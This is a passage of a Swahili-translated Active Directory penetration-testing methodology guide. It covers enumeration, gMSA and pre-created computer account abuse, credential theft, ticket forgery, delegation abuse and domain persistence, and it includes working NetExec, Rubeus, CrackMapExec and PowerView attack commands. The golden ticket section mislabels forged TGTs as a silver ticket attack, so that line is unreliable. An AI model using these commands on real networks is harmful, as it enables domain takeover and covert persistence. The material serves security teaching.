- Unaweza pia kutafuta kwenye hifadhidata ya LDAP kwa kutumia **ldapsearch** ili kutafuta vitambulisho vya kuingia katika sehemu za _userPassword_ na _unixUserPassword_, au hata katika madokezo ya mtumiaji ya _description_ na _info_ . Tokeni isiyo na lebo inayofanana na nenosiri katika _info_ ni kitu kinachoweza kuwa nenosiri tu: thibitisha matumizi na uhalali wake kando, na usijumuishe maudhui ya madokezo katika matokeo ya kawaida ya kuhesabu. Tazama [Nenosiri katika maoni ya mtumiaji wa AD kwenye PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) kwa mbinu nyingine.
- Kagua hati za kuingia kwenye kikoa na za kupanga hifadhi za mtandao ambazo **una ruhusa ya kufikia** chini ya `\\<dc>\NETLOGON` au `\\<dc>\SYSVOL\<domain>\scripts` pale ruhusa inapokuruhusu. [Microsoft inaeleza](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) jukumu la sehemu ya NETLOGON kama saraka ya hati. Orodhesha majina kwanza, kisha kagua hati zinazohusika tu ambazo zinaweza kusomwa, ukiweka kikomo cha ukubwa; usitoe maudhui ya sehemu nzima wala kuonyesha thamani za vitambulisho vya kuingia wakati wa kuhesabu kwa kawaida. Wito wa PowerShell kwa [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **haulindi** nenosiri halisi lililohifadhiwa ndani ya hati. Wito pekee hauthibitishi kuwa siri imewekwa moja kwa moja kwenye msimbo: fuatilia chanzo chake halisi, kisha hakiki kando akaunti, uhalali wa kitambulisho, na ruhusa. Hati ya kikoa ni ukaguzi wa sehemu za kushiriki za mbali, tofauti na uorodheshaji wa mifumo ya ndani.
- Ikiwa unatumia **Linux**, unaweza pia kuorodhesha kikoa kwa kutumia [**pywerview**](https://github.com/the-useless-one/pywerview).
- Unaweza pia kujaribu zana za kiotomatiki kama:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Kutoa orodha ya watumiaji wote wa kikoa**

  Ni rahisi sana kupata majina yote ya watumiaji wa kikoa kutoka Windows (`net user /domain` ,`Get-DomainUser` au `wmic useraccount get name,sid`). Kwenye Linux, unaweza kutumia: `GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` au `enum4linux -a -u "user" -p "password" <DC IP>`

> Ingawa sehemu hii ya Uorodheshaji inaonekana fupi, ndiyo sehemu muhimu zaidi kuliko zote. Fungua viungo (hasa vya cmd, powershell, powerview na BloodHound), jifunze jinsi ya kuorodhesha kikoa, na fanya mazoezi hadi ujisikie huru. Wakati wa tathmini, huu utakuwa wakati muhimu wa kutafuta njia yako ya kufikia DA au kuamua kwamba hakuna kinachoweza kufanywa.

### <span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>Akaunti za kompyuta zilizoundwa mapema zinazotabirika -> ufikiaji wa nenosiri la gMSA

Akaunti za kompyuta zilizotayarishwa kwa ajili ya kujiunga na mifumo ya zamani zinaweza kuhifadhi nenosiri la awali linalotabirika. Moduli ya `pre2k` ya NetExec hutambua thamani bainifu ya `userAccountControl` `4128` (`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`) na kujaribu kupata Kerberos TGT kwa kutumia herufi 14 za kwanza za jina la kompyuta lililoandikwa kwa herufi ndogo, bila `$` ya mwisho. Ichukulie thamani hii ya UAC kama kigezo cha kuchagua zinazoweza kufaa, badala ya kudhani kwamba kuwa mwanachama wa **Pre-Windows 2000 Compatible Access** pekee kunathibitisha kuwa nenosiri ni dhaifu.<sup>[[18]](#references)[[20]](#references)</sup>

Tumia uorodheshaji wa LDAP ulioidhinishwa kujaribu zinazoweza kufaa na kuhifadhi TGT zilizofaulu. `ALL=True` hupanua majaribio zaidi ya vitu vinavyolingana na kichujio chaguomsingi cha `4128`.<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

Jaribio la kuunganisha chaguomsingi/NTLM likishindwa, hilo **halibatilishi** ugunduzi huu: jaribu kwa kutumia `-k`, FQDN inayoelekezwa kwa DC, na saa iliyosawazishwa na KDC. Uendeshaji wa moduli uliofaulu huandika orodha za zinazoweza kufaa na ccaches zilizopatikana chini ya `~/.nxc/modules/pre2k/`.<sup>[[18]](#references)[[20]](#references)</sup>

Baada ya kuingilia akaunti ya kompyuta, chunguza uanachama wake katika vikundi vilivyopachikwa na ruhusa zake za kutoka. Hasa, akaunti zilizotajwa kwenye kifafanuzi cha usalama cha `msDS-GroupMSAMembership` cha gMSA zinaweza kusoma `msDS-ManagedPassword`; matokeo ya `--gmsa` ya NetExec huonyesha akaunti zinazoruhusiwa na kurejesha heshi ya sasa ya NT ikiwa kompyuta inayothibitisha utambulisho imeidhinishwa.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

Kisha ichunguze gMSA iliyopatikana kama kitambulisho kingine chochote: kagua uanachama katika vikundi vya ndani/kikoa, haki za kuingia, SPN, ukabidhi, na huduma zinazoweza kufikiwa kabla ya kujaribu pass-the-hash. Njia hii ya kupata taarifa kupitia ACL ni tofauti na [Golden gMSA/dMSA](golden-dmsa-gmsa.md), ambayo hukokotoa manenosiri yaliyodhibitiwa baada ya kuathiriwa kwa ufunguo msingi wa KDS.<sup>[[20]](#references)</sup>

Akaunti ya kompyuta inaweza pia kuwa na udhibiti wa kutoka juu ya vitu au vikundi vingine vya kompyuta. Baada ya kupata moja, chunguza kando uanachama wake katika vikundi vilivyopachikwa na ACL zake zinazotumika: ruhusa ya kuandika kwenye kitu kingine cha kompyuta inaweza kuwezesha mabadiliko ya akaunti, na haki za uanachama wa kikundi zinaweza kusababisha jukumu la kuingia. Alama ya akaunti iliyoundwa kimakusudi, kanuni ya majina inayotabirika, au uhusiano wa `GenericWrite` pekee havithibitishi njia nzima.

Nakala inayosomeka ya data ya `msDS-ManagedPassword` katika faili, hifadhi ya pamoja au nakala rudufu ni njia tofauti ya kufichuka: ACL ya kusoma ya LDAP haiwezi kulinda nakala iliyohifadhiwa kwingine. Thibitisha kuwa data hiyo ni blob ya managed-password kabla ya kuitafsiri, na itofautishe na usomaji wa LDAP ulioidhinishwa na utoaji wa ufunguo mkuu wa KDS.

### Kerberoast

Kerberoasting huhusisha kupata **tiketi za TGS** zinazotumiwa na huduma zinazohusishwa na akaunti za watumiaji na kuvunja usimbaji wake—unaotegemea manenosiri ya watumiaji—**nje ya mtandao**.

Maelezo zaidi kuhusu hili:


{{#ref}}
kerberoast.md
{{#endref}}

### <span class="translation-source-anchor" id="remote-connection-rdp-ssh-ftp-win-rm-etc"></span>Muunganisho wa mbali (RDP, SSH, FTP, Win-RM, n.k.)

Baada ya kupata baadhi ya vitambulisho, unaweza kuangalia kama una ufikiaji wa **mashine** yoyote. Kwa hilo, unaweza kutumia **CrackMapExec** kujaribu kuunganisha kwenye seva kadhaa kwa kutumia itifaki tofauti, kulingana na uchanganuzi wako wa milango.

### <span class="translation-source-anchor" id="local-privilege-escalation"></span>Kuongeza Haki za Mtumiaji wa Ndani

Ikiwa umeiba vitambulisho au una kipindi kama mtumiaji wa kawaida wa kikoa na unaweza kufikia **mashine yoyote katika kikoa**, tafuta njia ya **kuongeza ruhusa ndani ya mashine na kukusanya vitambulisho**. Ruhusa za msimamizi wa ndani zinaweza kukuwezesha **kutupa hash za watumiaji wengine** kutoka kwenye kumbukumbu (LSASS) na hifadhi ya ndani (SAM).

Kuna ukurasa kamili katika kitabu hiki kuhusu [**kuongeza ruhusa za ndani katika Windows**](../windows-local-privilege-escalation/index.html) na [**orodha hakiki**](../checklist-windows-privilege-escalation.md). Pia, usisahau kutumia [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite).

### <span class="translation-source-anchor" id="current-session-tickets"></span>Tiketi za Kipindi cha Sasa

Ni **nadra sana** kupata **tiketi** katika akaunti ya sasa ya mtumiaji ambazo **zinakupa ruhusa ya kufikia** rasilimali zisizotarajiwa, lakini unaweza kuangalia:

```bash
## List all tickets (if not admin, only current user tickets)
.\Rubeus.exe triage
## Dump the interesting one by luid
.\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
[IO.File]::WriteAllBytes("ticket.kirbi", [Convert]::FromBase64String("<BASE64_TICKET>"))
```

### <span class="translation-source-anchor" id="ntlm-relay-1"></span>Uelekezaji upya wa NTLM

Ukiwa na vitambulisho vya kikoa au kipindi cha mtumiaji, chunguza tena [**mashambulizi ya relay**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) ya NTLM: mbinu za uhesabuji ulioidhinishwa na kulazimisha uthibitishaji zinaweza kufichua njia za relay ambazo hazikupatikana wakati wa uchunguzi wa awali bila uthibitishaji.

### <span class="translation-source-anchor" id="looks-for-creds-in-computer-shares--smb-shares"></span>Kutafuta Vitambulisho katika Hifadhi za Pamoja za Kompyuta | Hifadhi za Pamoja za SMB

Kwa kuwa sasa una baadhi ya vitambulisho vya msingi, unapaswa kuangalia kama unaweza **kupata** **faili zozote za kuvutia zinazoshirikiwa ndani ya AD**. Unaweza kufanya hivyo mwenyewe, lakini ni kazi inayochosha na inayojirudia (hasa ukipata mamia ya hati za kukagua).

[**Fuata kiungo hiki ili ujifunze kuhusu zana unazoweza kutumia.**](../../network-services-pentesting/pentesting-smb/index.html#domain-shared-folders-search)

### <span class="translation-source-anchor" id="steal-ntlm-creds-1"></span>Kuiba Vitambulisho vya NTLM

Ikiwa unaweza **kufikia kompyuta nyingine au hifadhi za pamoja** , unaweza **kuweka faili** (kama faili ya SCF) ambazo zikifikiwa kwa namna fulani zit**asababisha uthibitishaji wa NTLM dhidi yako** , ili uweze **kuiba** **changamoto ya NTLM** na kuivunja:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2021-1675cve-2021-34527-printnightmare"></span>CVE-2021-1675/CVE-2021-34527 Ndoto Mbaya ya Uchapishaji

Athari hii ilimwezesha mtumiaji yeyote aliyeidhinishwa **kuhujumu kidhibiti cha kikoa**.


{{#ref}}
printnightmare.md
{{#endref}}

## <span class="translation-source-anchor" id="privilege-escalation-on-active-directory-with-privileged-credentialssession"></span>Kuongeza marupurupu kwenye Active Directory KWA kutumia vitambulisho/seshi zilizo na marupurupu

**Kwa mbinu zifuatazo, mtumiaji wa kawaida wa kikoa hatoshi; unahitaji marupurupu/vitambulisho maalum ili kutekeleza mashambulizi haya.**

### <span class="translation-source-anchor" id="hash-extraction"></span>Utoaji wa heshi

Tunatumaini umefanikiwa **kuvunja akaunti ya msimamizi wa ndani** kwa kutumia [AsRepRoast](asreproast.md), [unyunyiziaji wa manenosiri](password-spraying.md), [Kerberoast](kerberoast.md), [Responder](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md) ikijumuisha uelekezaji upya, [EvilSSDP](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md), [kuinua ruhusa ndani ya mfumo](../windows-local-privilege-escalation/index.html).\
Kisha, ni wakati wa kutoa heshi zote zilizo kwenye kumbukumbu na kwenye mashine.\
[**Soma ukurasa huu kuhusu njia mbalimbali za kupata heshi.**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

### <span class="translation-source-anchor" id="pass-the-hash"></span>Kupitisha heshi

**Ukipata heshi ya mtumiaji**, unaweza kuitumia **kuiga utambulisho wake** .\
Unahitaji kutumia **zana** ambayo **itatekeleza** **uthibitishaji wa NTLM kwa kutumia** hiyo **heshi**, **au** unaweza kuunda **sessionlogon** mpya na **kuingiza** **heshi** hiyo ndani ya **LSASS**, ili kila **uthibitishaji wa NTLM unapotekelezwa**, **heshi hiyo itumike.** Hivi ndivyo chaguo la mwisho, ambalo ndilo hufanywa na mimikatz.\
[**Soma ukurasa huu kwa maelezo zaidi.**](../ntlm/index.html#pass-the-hash)

### <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Kuhusu Kupitisha Hashi/Kupitisha Ufunguo

Shambulio hili hulenga **kutumia heshi ya NTLM ya mtumiaji kuomba tiketi za Kerberos**, kama njia mbadala ya mbinu ya kawaida ya Pass The Hash kupitia itifaki ya NTLM. Kwa hiyo, linaweza kuwa **muhimu hasa kwenye mitandao ambako itifaki ya NTLM imezimwa** na **Kerberos pekee ndiyo inaruhusiwa** kama itifaki ya uthibitishaji.


{{#ref}}
over-pass-the-hash-pass-the-key.md
{{#endref}}

### <span class="translation-source-anchor" id="pass-the-ticket"></span>Kupitisha Tiketi

Katika mbinu ya shambulio la **Pass The Ticket (PTT)** , washambuliaji **huiba tiketi ya uthibitishaji ya mtumiaji** badala ya nenosiri au thamani za heshi. Kisha tiketi hiyo iliyoibwa hutumiwa **kuiga utambulisho wa mtumiaji**, na kupata ufikiaji usioidhinishwa wa rasilimali na huduma ndani ya mtandao.


{{#ref}}
pass-the-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="credentials-reuse"></span>Kutumia tena Vitambulisho

Ikiwa una **heshi** au **nenosiri** la **msimamizi wa ndani**, unapaswa kujaribu **kuingia ndani ya mfumo** kwenye **kompyuta nyingine** ukitumia vitambulisho hivyo.

```bash
# Local Auth Spray (once you found some local admin pass or hash)
## --local-auth flag indicate to only try 1 time per machine
crackmapexec smb --local-auth 10.10.10.10/23 -u administrator -H 10298e182387f9cab376ecd08491764a0 | grep +
```

> [!WARNING]
> Kumbuka kuwa hili husababisha **kelele nyingi** , na **LAPS** inaweza **kulipunguza** .

### <span class="translation-source-anchor" id="mssql-abuse--trusted-links"></span>Matumizi Mabaya ya MSSQL na Viungo Vinavyoaminika

Ikiwa mtumiaji ana ruhusa za **kufikia matukio ya MSSQL**, anaweza kutumia fursa hiyo **kutekeleza amri** kwenye seva pangishi ya MSSQL (ikiwa inaendeshwa kama SA), **kuiba** **heshi** ya NetNTLM au hata kutekeleza **shambulio** la **upelekezaji upya**.\
Ikiwa tukio la MSSQL linaaminika kupitia kiungo cha hifadhidata kutoka kwa tukio jingine, mtumiaji mwenye marupurupu kwenye hifadhidata iliyounganishwa anaweza **kutumia uhusiano huo wa uaminifu kutekeleza hoja kwenye tukio jingine**. Dhamana hizi zinaweza kuunganishwa na hatimaye kufikia hifadhidata iliyosanidiwa vibaya ambamo mtumiaji anaweza kutekeleza amri.\
**Viungo kati ya hifadhidata hufanya kazi hata katika amana za misitu tofauti.**


{{#ref}}
abusing-ad-mssql.md
{{#endref}}

### <span class="translation-source-anchor" id="it-assetdeployment-platforms-abuse"></span>Matumizi mabaya ya mifumo ya usimamizi wa mali na usambazaji wa TEHAMA

Mara nyingi mifumo ya wahusika wengine ya kuorodhesha vifaa na kusambaza programu hufichua njia zenye nguvu za kupata vitambulisho na kutekeleza msimbo. Tazama:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

{{#ref}}
lansweeper-security.md
{{#endref}}

### <span class="translation-source-anchor" id="unconstrained-delegation"></span>Uwakilishaji Bila Vikwazo

Ukipata kitu chochote cha Kompyuta chenye sifa ya [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) na una haki za kikoa kwenye kompyuta hiyo, utaweza kutoa TGT kutoka kwenye kumbukumbu ya kila mtumiaji anayeingia kwenye kompyuta hiyo.\
Kwa hivyo, ikiwa **Msimamizi wa Kikoa ataingia kwenye kompyuta hiyo**, utaweza kutoa TGT yake na kujifanya yeye kwa kutumia [Pass the Ticket](pass-the-ticket.md).\
Shukrani kwa uwakilishaji wenye vikwazo, unaweza hata **kuhujumu kiotomatiki Seva ya Kuchapisha** (tunatumaini itakuwa DC).


{{#ref}}
unconstrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="constrained-delegation"></span>Uwakilishaji Wenye Vikwazo

Ikiwa mtumiaji au kompyuta imeruhusiwa kwa "Uwakilishaji Wenye Vikwazo", itaweza **kuiga mtumiaji yeyote ili kufikia baadhi ya huduma kwenye kompyuta**.\
Kisha, ukihujumu **hashi** ya mtumiaji/kompyuta hiyo, utaweza **kuiga mtumiaji yeyote** (hata wasimamizi wa kikoa) ili kufikia baadhi ya huduma.


{{#ref}}
constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="resourced-based-constrain-delegation"></span>Uwakilishaji Wenye Vikwazo Kulingana na Rasilimali

Kuwa na ruhusa ya **WRITE** kwenye kitu cha Active Directory cha kompyuta ya mbali huwezesha kupata utekelezaji wa msimbo wenye **haki za juu**:


{{#ref}}
resource-based-constrained-delegation.md
{{#endref}}

### <span class="translation-source-anchor" id="permissionsacls-abuse"></span>Matumizi Mabaya ya Ruhusa/ACL

Mtumiaji aliyehujumiwa anaweza kuwa na **haki za kuvutia kwenye baadhi ya vitu vya kikoa** zinazoweza kukuwezesha **kusonga** kando/**kuongeza** haki.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="printer-spooler-service-abuse"></span>Matumizi mabaya ya huduma ya Print Spooler

Kugundua **huduma ya Spool inayosikiliza** ndani ya kikoa kunaweza **kutumiwa vibaya** ili **kupata vitambulisho vipya** na **kuongeza haki**.


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="third-party-sessions-abuse"></span>Matumizi mabaya ya vipindi vya watumiaji wengine

Ikiwa **watumiaji wengine** **wanafikia** mashine **iliyohujumiwa** , inawezekana **kukusanya vitambulisho kutoka kwenye kumbukumbu** na hata **kuingiza beacon katika michakato yao** ili kujifanya wao.\
Kwa kawaida watumiaji hufikia mfumo kupitia RDP, kwa hivyo hapa kuna jinsi ya kufanya mashambulizi kadhaa dhidi ya vipindi vya RDP vya watumiaji wengine:


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### LAPS

**LAPS** hutoa mfumo wa kudhibiti **nenosiri la Msimamizi wa ndani** kwenye kompyuta zilizounganishwa kwenye kikoa, na kuhakikisha kuwa **limewekwa nasibu**, ni la kipekee, na **hubadilishwa** mara kwa mara. Nenosiri hizi huhifadhiwa katika Active Directory na ufikiaji hudhibitiwa kupitia ACL ili watumiaji walioidhinishwa pekee waweze kuzifikia. Ukiwa na ruhusa za kutosha kufikia manenosiri haya, inawezekana kuhamia kwenye kompyuta nyingine.


{{#ref}}
laps.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-theft"></span>Wizi wa vyeti

Kwa maelezo kuhusu usajili wa AD CS, ulinganishaji wa vyeti na uhesabuji kabla ya kujaribu kuiba vyeti au kutumia vibaya violezo, angalia [muhtasari wa Vyeti vya AD](ad-certificates.md).

**Kukusanya vyeti** kutoka kwenye mashine iliyoathiriwa kunaweza kuwa njia ya kuongeza mamlaka ndani ya mazingira:


{{#ref}}
ad-certificates/certificate-theft.md
{{#endref}}

### <span class="translation-source-anchor" id="certificate-templates-abuse"></span>Matumizi Mabaya ya Violezo vya Vyeti

Ikiwa **violezo vilivyo hatarini** vimesanidiwa, inawezekana kuvitumia vibaya ili kuongeza mamlaka:


{{#ref}}
ad-certificates/domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="post-exploitation-with-high-privilege-account"></span>Shughuli za baada ya unyonyaji kwa kutumia akaunti yenye mamlaka ya juu

### <span class="translation-source-anchor" id="dumping-domain-credentials"></span>Kutoa Hati Tambulishi za Kikoa

Mara tu unapopata mamlaka ya **Msimamizi wa Kikoa** au, bora zaidi, ya **Msimamizi wa Biashara** , unaweza **kutoa** **hifadhidata ya kikoa**: _ntds.dit_.

[**Maelezo zaidi kuhusu shambulio la DCSync yanapatikana hapa**](dcsync.md).

[**Maelezo zaidi kuhusu jinsi ya kuiba NTDS.dit yanapatikana hapa**](https://github.com/carlospolop/hacktricks/blob/master/windows-hardening/active-directory-methodology/broken-reference/README.md)

Nakala rudufu inayosomeka na iliyo katika mfumo wa jalada, yenye `ntds.dit` pamoja na hive ya `SYSTEM`, inapaswa kuchukuliwa kuwa nyenzo ya saraka iliyofichuka hata kabla ya kuitoa. Hashi ya nenosiri iliyopitwa na wakati haimaanishi kuwa sifa nyingine za kitu hicho ziko salama: sehemu kama `description` zinaweza kuwa na hati tambulishi au maelezo ya kiutendaji. Kagua majina ya vipengee vilivyomo kwenye jalada kwanza na usijumuishe maudhui ya hifadhidata yaliyotolewa kwenye matokeo ya kawaida ya uhesabuji.

### <span class="translation-source-anchor" id="privesc-as-persistence"></span>Kuongeza Mamlaka kama Mbinu ya Kudumu

Baadhi ya mbinu zilizojadiliwa hapo awali zinaweza kutumiwa kudumisha ufikiaji.\
Kwa mfano, unaweza:

- Kuwafanya watumiaji wawe katika hatari ya [**Kerberoast**](kerberoast.md)

  ```bash
  Set-DomainObject -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}r
  ```

- Kuwafanya watumiaji wawe katika hatari ya [**ASREPRoast**](asreproast.md)

  ```bash
  Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
  ```

- Kumpa mtumiaji ruhusa za [**DCSync**](#dcsync)

  ```bash
  Add-DomainObjectAcl -TargetIdentity "DC=SUB,DC=DOMAIN,DC=LOCAL" -PrincipalIdentity bfarmer -Rights DCSync
  ```

### <span class="translation-source-anchor" id="silver-ticket"></span>Tiketi ya Fedha

Shambulio la **Silver Ticket** hutengeneza **tiketi halali ya Huduma ya Utoaji Tiketi (TGS)** kwa huduma mahususi kwa kutumia **hashi ya NTLM** (kwa mfano, **hashi ya akaunti ya PC**). Mbinu hii hutumiwa **kufikia ruhusa za huduma**.


{{#ref}}
silver-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="golden-ticket"></span>Tiketi ya Dhahabu

Shambulio la **Golden Ticket** linahusisha mshambuliaji kupata ufikiaji wa **hashi ya NTLM ya akaunti ya krbtgt** katika mazingira ya Active Directory (AD). Akaunti hii ni ya kipekee kwa sababu hutumiwa kusaini **tiketi zote za Utoaji Tiketi (TGT)**, ambazo ni muhimu kwa uthibitishaji ndani ya mtandao wa AD.

Mshambuliaji akishapata heshi hii, anaweza kuunda **TGT** za akaunti yoyote anayoichagua (shambulio la tiketi ya fedha).


{{#ref}}
golden-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="diamond-ticket"></span>Tiketi ya Almasi

Hizi ni kama tiketi za dhahabu zilizoghushiwa kwa njia ambayo **hupita mifumo ya kawaida ya kugundua tiketi za dhahabu.**


{{#ref}}
diamond-ticket.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-account-persistence"></span>**Kudumisha Uwepo wa Akaunti kwa Vyeti**

**Kuwa na vyeti vya akaunti au kuweza kuviomba** ni njia nzuri sana ya kudumisha uwepo ndani ya akaunti ya mtumiaji (hata akibadilisha nenosiri):


{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="certificates-domain-persistence"></span>**Kudumisha Uwepo kwenye Kikoa kwa Vyeti**

**Pia inawezekana kutumia vyeti kudumisha uwepo wenye mapendeleo ya juu ndani ya kikoa:**


{{#ref}}
ad-certificates/domain-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="adminsdholder-group"></span>Kikundi cha AdminSDHolder

Kipengee cha **AdminSDHolder** katika Active Directory huhakikisha usalama wa **vikundi vyenye mapendeleo** (kama vile Domain Admins na Enterprise Admins) kwa kutumia **Orodha Sanifu ya Udhibiti wa Ufikiaji (ACL)** katika vikundi hivi ili kuzuia mabadiliko yasiyoidhinishwa. Hata hivyo, kipengele hiki kinaweza kutumiwa vibaya; mshambuliaji akibadilisha ACL ya AdminSDHolder ili kumpa mtumiaji wa kawaida ufikiaji kamili, mtumiaji huyo hupata udhibiti mkubwa wa vikundi vyote vyenye mapendeleo. Kwa hivyo, hatua hii ya usalama iliyokusudiwa kulinda inaweza kuleta madhara, na kuruhusu ufikiaji usioidhinishwa isipofuatiliwa kwa makini.

[**Maelezo zaidi kuhusu Kikundi cha AdminDSHolder hapa.**](privileged-groups-and-token-privileges.md#adminsdholder-group)

### <span class="translation-source-anchor" id="dsrm-credentials"></span>Vitambulisho vya DSRM

Ndani ya kila **Kidhibiti cha Kikoa (DC)**, kuna akaunti ya **msimamizi wa ndani** . Kwa kupata haki za msimamizi kwenye mashine kama hiyo, heshi ya Msimamizi wa ndani inaweza kutolewa kwa kutumia **mimikatz**. Baada ya hapo, marekebisho ya sajili yanahitajika ili **kuwezesha kutumia nenosiri hili**, na hivyo kuruhusu ufikiaji wa mbali kwenye akaunti ya Msimamizi wa ndani.


{{#ref}}
dsrm-credentials.md
{{#endref}}

### <span class="translation-source-anchor" id="acl-persistence"></span>Kudumisha Uwepo kupitia ACL

Unaweza **kumpa** **ruhusa maalum** **mtumiaji** kwenye baadhi ya vipengee mahususi vya kikoa, ambazo zitamwezesha **kuongeza mapendeleo yake baadaye**.


{{#ref}}
acl-persistence-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="security-descriptors"></span>Vifafanuzi vya Usalama

**Vifafanuzi vya usalama** hutumika **kuhifadhi** **ruhusa** ambazo **kipengee** kina **juu ya** **kipengee**. Ukiweza tu **kufanya** **mabadiliko madogo** kwenye **kifafanuzi cha usalama** cha kipengee, unaweza kupata mapendeleo muhimu sana juu ya kipengee hicho bila kuhitaji kuwa mwanachama wa kikundi chenye mapendeleo.


{{#ref}}
security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="dynamic-objects-anti-forensics--evasion"></span>Vitu Vinavyobadilika: Kupinga Uchunguzi wa Kiforensiki / Kukwepa Ugunduzi

Tumia vibaya darasa saidizi la `dynamicObject` kuunda kanuni kuu/GPO/rekodi za DNS za muda mfupi zenye `entryTTL`/`msDS-Entry-Time-To-Die`; hujifuta zenyewe bila kuacha alama za kufutwa, na kufuta ushahidi wa LDAP huku zikiziacha SID zilizoachwa, marejeleo ya `gPLink` yaliyovunjika, au majibu ya DNS yaliyohifadhiwa kwenye akiba (kwa mfano, kuchafua ACE za AdminSDHolder au kuelekeza upya `gPCFileSysPath`/DNS iliyounganishwa na AD kwa nia mbaya).

{{#ref}}
ad-dynamic-objects-anti-forensics.md
{{#endref}}

### <span class="translation-source-anchor" id="skeleton-key"></span>Ufunguo Mkuu

Badilisha **LSASS** kwenye kumbukumbu ili kuweka **nenosiri la jumla**, na kupata ufikiaji wa akaunti zote za kikoa.


{{#ref}}
skeleton-key.md
{{#endref}}

### <span class="translation-source-anchor" id="custom-ssp"></span>SSP Maalum

[Jifunze hapa SSP (Mtoa Huduma ya Usaidizi wa Usalama) ni nini.](../authentication-credentials-uac-and-efs/index.html#security-support-provider-interface-sspi)\
Unaweza kuunda **SSP yako mwenyewe** ili **kunasa** **maandishi wazi** ya **vitambulisho** vinavyotumika kufikia mashine.


{{#ref}}
custom-ssp.md
{{#endref}}

### DCShadow

Husajili **Kidhibiti Kipya cha Kikoa** katika AD na kukitumia **kusukuma sifa** (SIDHistory, SPNs...) kwenye vitu vilivyobainishwa **bila** kuacha **kumbukumbu** zozote kuhusu **marekebisho**. Unahitaji haki za **DA** na uwe ndani ya **kikoa kikuu**.\
Kumbuka kwamba ukitumia data isiyo sahihi, kumbukumbu mbaya sana zitaonekana.


{{#ref}}
dcshadow.md
{{#endref}}

### <span class="translation-source-anchor" id="laps-persistence"></span>Uendelevu wa LAPS

Hapo awali tulijadili jinsi ya kuongeza haki ikiwa una **ruhusa za kutosha kusoma nywila za LAPS**. Hata hivyo, nywila hizi pia zinaweza kutumiwa **kudumisha uendelevu**.\
Angalia:


{{#ref}}
laps.md
{{#endref}}

## <span class="translation-source-anchor" id="forest-privilege-escalation---domain-trusts"></span>Kuongeza Haki katika Forest - Uaminifu wa Vikoa

Microsoft huichukulia **Forest** kuwa mpaka wa usalama. Hii ina maana kwamba **kuhujumu kikoa kimoja kunaweza kusababisha Forest nzima kuhujumiwa**.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

[**Uaminifu wa kikoa**](<http://technet.microsoft.com/en-us/library/cc759554(v=ws.10).aspx>) ni utaratibu wa usalama unaomwezesha mtumiaji kutoka **kikoa** kimoja kufikia rasilimali katika **kikoa** kingine. Kimsingi, huunda muunganisho kati ya mifumo ya uthibitishaji ya vikoa hivyo viwili, na kuruhusu uthibitishaji kupita bila matatizo. Vikoa vinapoweka uaminifu, hubadilishana na kuhifadhi **funguo** maalum ndani ya **Vidhibiti vya Vikoa (DCs)**, ambazo ni muhimu kwa uadilifu wa uaminifu huo.

